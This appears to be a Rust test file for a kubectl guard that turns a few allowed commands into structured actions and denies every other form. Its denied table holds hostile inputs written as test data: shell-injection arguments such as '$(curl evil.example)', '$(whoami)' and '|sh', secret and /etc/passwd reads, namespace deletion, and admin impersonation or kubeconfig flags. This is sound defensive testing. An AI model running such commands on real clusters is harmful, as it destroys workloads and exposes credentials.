//! The `guard kubectl` translation table (API.md section 13): every form that maps to an action, and
//! the forms that do not, which become `kubectl.<verb>` with the argument vector and are denied by the
//! server.

#![allow(clippy::unwrap_used)]

use guard::kubectl::{ClientFlags, Translation, parse};
use serde_json::{Value, json};

fn args(s: &str) -> Vec<String> {
    s.split_whitespace().map(String::from).collect()
}

fn mapped(cmd: &str) -> Value {
    match parse(&args(cmd)).translation {
        Translation::Action(m) => Value::Object(m),
        Translation::Denied { action, .. } => panic!("{cmd:?} was denied as {action}"),
    }
}

fn body(action: &str, ns: Option<&str>, kind: &str, name: &str, params: Value) -> Value {
    let mut target = json!({ "kind": kind, "name": name });
    if let Some(ns) = ns {
        target["namespace"] = json!(ns);
    }
    json!({ "action": action, "target": target, "params": params })
}

#[test]
fn every_form_maps_to_its_action() {
    let table: Vec<(&str, Value)> = vec![
        (
            "rollout restart deployment/checkout -n shop",
            body("restart", Some("shop"), "Deployment", "checkout", json!({})),
        ),
        (
            "rollout restart statefulset/db -n data",
            body("restart", Some("data"), "StatefulSet", "db", json!({})),
        ),
        (
            "rollout restart daemonset/agent -n mon",
            body("restart", Some("mon"), "DaemonSet", "agent", json!({})),
        ),
        // flags may come before the words, as kubectl allows
        (
            "-n shop rollout restart deployment/checkout",
            body("restart", Some("shop"), "Deployment", "checkout", json!({})),
        ),
        (
            "rollout undo deployment/checkout -n shop",
            body(
                "rollback",
                Some("shop"),
                "Deployment",
                "checkout",
                json!({}),
            ),
        ),
        (
            "rollout undo deployment/checkout -n shop --to-revision=6",
            body(
                "rollback",
                Some("shop"),
                "Deployment",
                "checkout",
                json!({"to_revision": 6}),
            ),
        ),
        (
            "scale deployment/checkout -n shop --replicas=6",
            body(
                "scale",
                Some("shop"),
                "Deployment",
                "checkout",
                json!({"replicas": 6}),
            ),
        ),
        (
            "scale --replicas=0 statefulset/db -n data",
            body(
                "scale",
                Some("data"),
                "StatefulSet",
                "db",
                json!({"replicas": 0}),
            ),
        ),
        (
            "delete pod checkout-7f9c-abcde -n shop",
            body(
                "delete_pod",
                Some("shop"),
                "Pod",
                "checkout-7f9c-abcde",
                json!({}),
            ),
        ),
        (
            "delete pod checkout-7f9c-abcde -n shop --grace-period=30",
            body(
                "delete_pod",
                Some("shop"),
                "Pod",
                "checkout-7f9c-abcde",
                json!({"grace_period_seconds": 30}),
            ),
        ),
        (
            "cordon worker-1",
            body("cordon", None, "Node", "worker-1", json!({})),
        ),
        (
            "uncordon worker-1.example.internal",
            body(
                "uncordon",
                None,
                "Node",
                "worker-1.example.internal",
                json!({}),
            ),
        ),
        (
            "get deployment checkout -n shop",
            body("status", Some("shop"), "Deployment", "checkout", json!({})),
        ),
        (
            "get statefulset db -n data",
            body("status", Some("data"), "StatefulSet", "db", json!({})),
        ),
        (
            "get daemonset agent -n mon",
            body("status", Some("mon"), "DaemonSet", "agent", json!({})),
        ),
        (
            "get pod checkout-7f9c-abcde -n shop",
            body(
                "status",
                Some("shop"),
                "Pod",
                "checkout-7f9c-abcde",
                json!({}),
            ),
        ),
        (
            "get node worker-1",
            body("status", None, "Node", "worker-1", json!({})),
        ),
        (
            "rollout status deployment/checkout -n shop",
            body("status", Some("shop"), "Deployment", "checkout", json!({})),
        ),
        (
            "rollout status statefulset/db -n data",
            body("status", Some("data"), "StatefulSet", "db", json!({})),
        ),
    ];
    for (cmd, want) in table {
        assert_eq!(mapped(cmd), want, "{cmd}");
    }
}

#[test]
fn guard_flags_are_taken_anywhere_and_not_sent_as_kubectl() {
    let a: Vec<String> = vec![
        "--reason".into(),
        "pods crash-looping since 10:02; restart".into(),
        "rollout".into(),
        "restart".into(),
        "deployment/checkout".into(),
        "--dry-run".into(),
        "-n".into(),
        "shop".into(),
        "--evidence-file=/tmp/ev.json".into(),
        "--decision-ref".into(),
        "odys:decision:1".into(),
        "--wait".into(),
        "-o".into(),
        "json".into(),
    ];
    let p = parse(&a);
    assert_eq!(
        p.flags,
        ClientFlags {
            reason: Some("pods crash-looping since 10:02; restart".into()),
            evidence_file: Some("/tmp/ev.json".into()),
            decision_ref: Some("odys:decision:1".into()),
            dry_run: true,
            wait: true,
            json: true,
        }
    );
    assert_eq!(p.translation.action_name(), "restart");

    // A reason that looks like a kubectl command is only a reason.
    let a: Vec<String> = vec![
        "rollout".into(),
        "restart".into(),
        "deployment/checkout".into(),
        "-n".into(),
        "shop".into(),
        "--reason=delete namespace shop --all; $(id)".into(),
    ];
    assert_eq!(parse(&a).translation.action_name(), "restart");
}

/// Each command and the action name it is submitted as.
fn denied_table() -> Vec<(Vec<String>, &'static str)> {
    let mut t: Vec<(Vec<String>, &'static str)> = vec![
        // other verbs
        (args("delete namespace shop"), "kubectl.delete"),
        (args("delete ns shop"), "kubectl.delete"),
        (args("exec -it checkout-7f9c -n shop -- sh"), "kubectl.exec"),
        (args("get secret db-password -n shop"), "kubectl.get"),
        (args("get secrets -n shop -o yaml"), "kubectl.get"),
        (args("apply -f evil.yaml"), "kubectl.apply"),
        (args("edit deployment/checkout -n shop"), "kubectl.edit"),
        (
            args("patch deployment checkout -n shop -p {\"spec\":{}}"),
            "kubectl.patch",
        ),
        (args("cp shop/checkout-7f9c:/etc/passwd ./x"), "kubectl.cp"),
        (
            args("port-forward svc/db 5432 -n data"),
            "kubectl.port_forward",
        ),
        (args("drain worker-1 --ignore-daemonsets"), "kubectl.drain"),
        (args("logs checkout-7f9c -n shop"), "kubectl.logs"),
        (
            args("label ns shop guard.odys.dev/protected-"),
            "kubectl.label",
        ),
        (args("auth can-i '*' '*'"), "kubectl.auth"),
        (args("config view --raw"), "kubectl.config"),
        (
            args("get --raw /api/v1/namespaces/shop/secrets"),
            "kubectl.get",
        ),
        (
            args("debug node/worker-1 -it --image=busybox"),
            "kubectl.debug",
        ),
        // aliases, plurals, case and missing namespace
        (
            args("rollout restart deploy/checkout -n shop"),
            "kubectl.rollout",
        ),
        (
            args("rollout restart deployments/checkout -n shop"),
            "kubectl.rollout",
        ),
        (
            args("rollout restart Deployment/checkout -n shop"),
            "kubectl.rollout",
        ),
        (
            args("rollout restart deployment/checkout"),
            "kubectl.rollout",
        ),
        (args("get deployment checkout"), "kubectl.get"),
        (args("get node worker-1 -n shop"), "kubectl.get"),
        (args("get po checkout-7f9c -n shop"), "kubectl.get"),
        (
            args("rollout history deployment/checkout -n shop"),
            "kubectl.rollout",
        ),
        (
            args("rollout undo statefulset/db -n data"),
            "kubectl.rollout",
        ),
        (
            args("rollout pause deployment/checkout -n shop"),
            "kubectl.rollout",
        ),
        // more than one resource, selectors, --all
        (
            args("rollout restart deployment/a deployment/b -n shop"),
            "kubectl.rollout",
        ),
        (args("delete pod a b -n shop"), "kubectl.delete"),
        (args("delete pod -l app=checkout -n shop"), "kubectl.delete"),
        (args("delete pod --all -n shop"), "kubectl.delete"),
        (args("rollout restart deployment -A"), "kubectl.rollout"),
        (
            args("scale deployment/checkout --replicas=3 --all -n shop"),
            "kubectl.scale",
        ),
        // dangerous or malformed parameters
        (
            args("delete pod checkout-7f9c -n shop --grace-period=0"),
            "kubectl.delete",
        ),
        (
            args("delete pod checkout-7f9c -n shop --force"),
            "kubectl.delete",
        ),
        (
            args("delete pod checkout-7f9c -n shop --cascade=orphan"),
            "kubectl.delete",
        ),
        (args("delete deployment checkout -n shop"), "kubectl.delete"),
        (args("scale deployment/checkout -n shop"), "kubectl.scale"),
        (
            args("scale deployment/checkout -n shop --replicas=-1"),
            "kubectl.scale",
        ),
        (
            args("scale deployment/checkout -n shop --replicas=+3"),
            "kubectl.scale",
        ),
        (
            args("scale deployment/checkout -n shop --replicas 3"),
            "kubectl.scale",
        ),
        (
            args("scale deployment/checkout -n shop --replicas=3 --replicas=9"),
            "kubectl.scale",
        ),
        (
            args("scale daemonset/agent -n mon --replicas=3"),
            "kubectl.scale",
        ),
        (
            args("rollout undo deployment/checkout -n shop --to-revision=0"),
            "kubectl.rollout",
        ),
        (
            args("rollout restart deployment/checkout -n shop --replicas=3"),
            "kubectl.rollout",
        ),
        (
            args("rollout restart deployment/checkout -n shop -n kube-system"),
            "kubectl.rollout",
        ),
        (
            args("rollout restart deployment/checkout -n Shop"),
            "kubectl.rollout",
        ),
        (
            args("rollout restart deployment/checkout --namespace shop"),
            "kubectl.rollout",
        ),
        (args("cordon worker-1 -n shop"), "kubectl.cordon"),
        // credential and endpoint flags
        (
            args("--kubeconfig /root/.kube/config rollout restart deployment/checkout -n shop"),
            "kubectl.rollout",
        ),
        (
            args(
                "rollout restart deployment/checkout -n shop --kubeconfig=/etc/kubernetes/admin.conf",
            ),
            "kubectl.rollout",
        ),
        (
            args("rollout restart deployment/checkout -n shop --as system:admin"),
            "kubectl.rollout",
        ),
        (
            args("--as=system:serviceaccount:odys-guard:odys-guard delete pod x -n shop"),
            "kubectl.delete",
        ),
        (
            args("rollout restart deployment/checkout -n shop --as-group system:masters"),
            "kubectl.rollout",
        ),
        (
            args("rollout restart deployment/checkout -n shop --context kind-guard"),
            "kubectl.rollout",
        ),
        (
            args("rollout restart deployment/checkout -n shop --token abc"),
            "kubectl.rollout",
        ),
        (
            args("rollout restart deployment/checkout -n shop --server https://10.0.0.1"),
            "kubectl.rollout",
        ),
        (
            args("rollout restart deployment/checkout -n shop --user admin"),
            "kubectl.rollout",
        ),
        // Guard's own flags misused
        (
            args("rollout restart deployment/checkout -n shop --dry-run=server"),
            "kubectl.rollout",
        ),
        (
            args("rollout restart deployment/checkout -n shop --dry-run --dry-run"),
            "kubectl.rollout",
        ),
        (
            args("rollout restart deployment/checkout -n shop -o yaml"),
            "kubectl.rollout",
        ),
        (
            args("rollout restart deployment/checkout -n shop --reason"),
            "kubectl.rollout",
        ),
        // `--` tricks
        (
            args("rollout restart -- deployment/checkout -n shop"),
            "kubectl.rollout",
        ),
        (args("delete pod -- -n -n shop"), "kubectl.delete"),
        (args("-- delete namespace shop"), "kubectl.delete"),
        (args("--"), "kubectl.unknown"),
        // shell injection: never run, and never a valid name
        (args("delete pod x;kubectl -n shop"), "kubectl.delete"),
        (
            args("delete pod x ; kubectl delete ns shop -n shop"),
            "kubectl.delete",
        ),
        (args("get pod $(whoami) -n shop"), "kubectl.get"),
        (args("get pod `id` -n shop"), "kubectl.get"),
        (
            args("rollout restart deployment/checkout&&rm -n shop"),
            "kubectl.rollout",
        ),
        (
            args("rollout restart deployment/../secrets -n shop"),
            "kubectl.rollout",
        ),
        (
            args("rollout restart deployment/checkout|sh -n shop"),
            "kubectl.rollout",
        ),
        (
            args("rollout restart deployment/checkout -n shop>/tmp/x"),
            "kubectl.rollout",
        ),
        (args("$(curl evil.example) restart"), "kubectl.__curl"),
        (args("PORT-FORWARD x"), "kubectl.port_forward"),
    ];
    // Arguments with spaces and unicode, as one argv entry each.
    t.push((
        vec![
            "delete".into(),
            "pod".into(),
            "checkout x".into(),
            "-n".into(),
            "shop".into(),
        ],
        "kubectl.delete",
    ));
    t.push((
        vec![
            "rollout".into(),
            "restart".into(),
            "deployment/che\u{202E}ckout".into(),
            "-n".into(),
            "shop".into(),
        ],
        "kubectl.rollout",
    ));
    t.push((
        vec![
            "rollout".into(),
            "restart".into(),
            "deployment/checkout".into(),
            "-n".into(),
            "shop\n".into(),
        ],
        "kubectl.rollout",
    ));
    t.push((vec!["délete".into(), "pod".into()], "kubectl.d_lete"));
    t
}

#[test]
fn everything_else_is_denied_with_the_arguments_kept() {
    let table = denied_table();
    assert!(table.len() >= 25);
    for (cmd, want) in table {
        match parse(&cmd).translation {
            Translation::Denied { action, args } => {
                assert_eq!(action, want, "{cmd:?}");
                assert_eq!(args, cmd, "arguments kept as typed");
            }
            Translation::Action(m) => panic!("{cmd:?} mapped to {m:?}"),
        }
    }
}

#[test]
fn denied_action_names_fit_the_action_pattern() {
    let long = vec!["x".repeat(300), "y".into()];
    let mut all = denied_table();
    all.push((long, ""));
    for (cmd, _) in all {
        if let Translation::Denied { action, .. } = parse(&cmd).translation {
            let b = action.as_bytes();
            assert!(b.len() <= 64 && b[0].is_ascii_lowercase(), "{action}");
            assert!(
                b.iter().all(|c| c.is_ascii_lowercase()
                    || c.is_ascii_digit()
                    || *c == b'_'
                    || *c == b'.'),
                "{action}"
            );
            assert!(action.starts_with("kubectl."));
        }
    }
}
